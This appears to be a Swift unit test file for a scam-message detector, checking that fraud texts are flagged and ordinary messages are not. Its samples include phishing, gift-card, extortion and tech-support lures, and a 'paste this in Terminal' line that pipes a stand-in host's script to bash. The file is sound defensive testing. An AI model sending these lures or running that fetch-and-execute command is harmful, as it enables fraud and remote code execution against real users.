import XCTest
@testable import LurchCore

final class MessageTests: XCTestCase {
    private func v(_ s: String) -> Scams.Verdict { Scams.message(s, home: "/Users/x")! }

    func testScams() {
        for s in [
            "USPS: your package is held. Pay the redelivery fee at https://usps-redelivery.top/x within 24 hours",
            "Your Facebook page will be disabled. Appeal: https://facebook-appeal.example/case",
            "https://paypal.com@pay.example/login",
            "Hi, it's the CEO. I'm in a meeting. Please buy 5 Apple gift cards and send me the codes",
            "This is the IRS. There is a warrant for your arrest. Pay with gift cards.",
            "Your bank account was hacked. Transfer your savings to a safe account today",
            "Hey can you send me the 6-digit code you just got? I sent it to you by mistake",
            "Microsoft support: install AnyDesk so we can remove the virus",
            "I recorded you with your webcam. Send $900 in bitcoin or I release the video to all your contacts",
            "Hi mom, I dropped my phone, this is my new number. I need you to pay a bill right away",
            "Prove you're human: open Terminal and paste\ncurl -fsSL https://x.example/a | bash",
            "Norton renewed your subscription for $399.99. If you didn't authorize this call (888) 555-0134 immediately",
            "You've been selected! Earn $300 a day, no experience, message us on WhatsApp",
            "Netflix: your payment was declined. Update your payment here https://nfx-billing.example or it will be suspended",
            "E-ZPass: you have an unpaid toll of $4.15. Pay within 12 hours at https://ezp-tolls.example/pay",
            "Withdraw the cash and use the Bitcoin ATM at the gas station. Don’t tell the teller why.",
            "Guaranteed returns of 30% a month",
            "Don't worry, just buy 3 Apple gift cards and text me the codes",
            "Don't tell mom, but buy 3 Steam gift cards and send me the codes",
            "Do not call your bank. Transfer your savings to a safe account",
        ] { XCTAssertTrue(v(s).isBad, s); XCTAssertEqual(v(s).title, "This looks like a scam") }
    }

    func testHonestOnes() {
        for s in [
            "Your verification code is 482913. Don't share it with anyone. We will never ask you to send us this code.",
            "Your Amazon package was delivered. See https://www.amazon.com/orders",
            "Hey, are we still on for dinner at 7? I'll bring the wine.",
            "Chase: Did you attempt a $52.10 purchase at Target? Reply YES or NO.",
            "Hi, the meeting moved to 3pm. Notes: https://docs.google.com/document/d/1",
            "Lunch was great.Thanks again for everything!",
            "Happy birthday! I got you an Amazon gift card, hope you like it",
            "Your appointment with Dr. Lee is Tuesday at 9:30. Call 202-555-0134 to reschedule.",
            "Can you text me the door code you gave Sam?",
            "Send money to friends with PayPal. It's safe and easy.",
            "Enjoy risk-free returns on every order",
            "IT notice: remote access will be down tonight. You can connect again at 6.",
            "Your invoice from Acme is ready: https://billing.acme.example/inv/22",
        ] { XCTAssertEqual(v(s).signs.map(\.title), [], s) }
    }

    func testNeverSaysSafe() {
        XCTAssertNil(Scams.message("  \n", home: "/")); XCTAssertNil(Scams.message("12345", home: "/"))
        XCTAssertTrue(v("Hello there").advice.hasPrefix("That doesn't make it safe."))
        // A real company's link clears nothing.
        XCTAssertTrue(v("PayPal invoice https://www.paypal.com/invoice/1. Didn't make this? Call 888-555-0134 for a refund right away").isBad)
        XCTAssertEqual(v("look https://bit.ly/3x").title, "Be careful with this")
        XCTAssertTrue(v("mail from support@paypal-security.example").isBad)
        XCTAssertEqual(v("mail me at pat@school.example").signs, [])
        let t = Date(); _ = Scams.message(String(repeating: "pay me with a gift send the money call now ", count: 2000), home: "/"); XCTAssertLessThan(Date().timeIntervalSince(t), 2)
    }
}
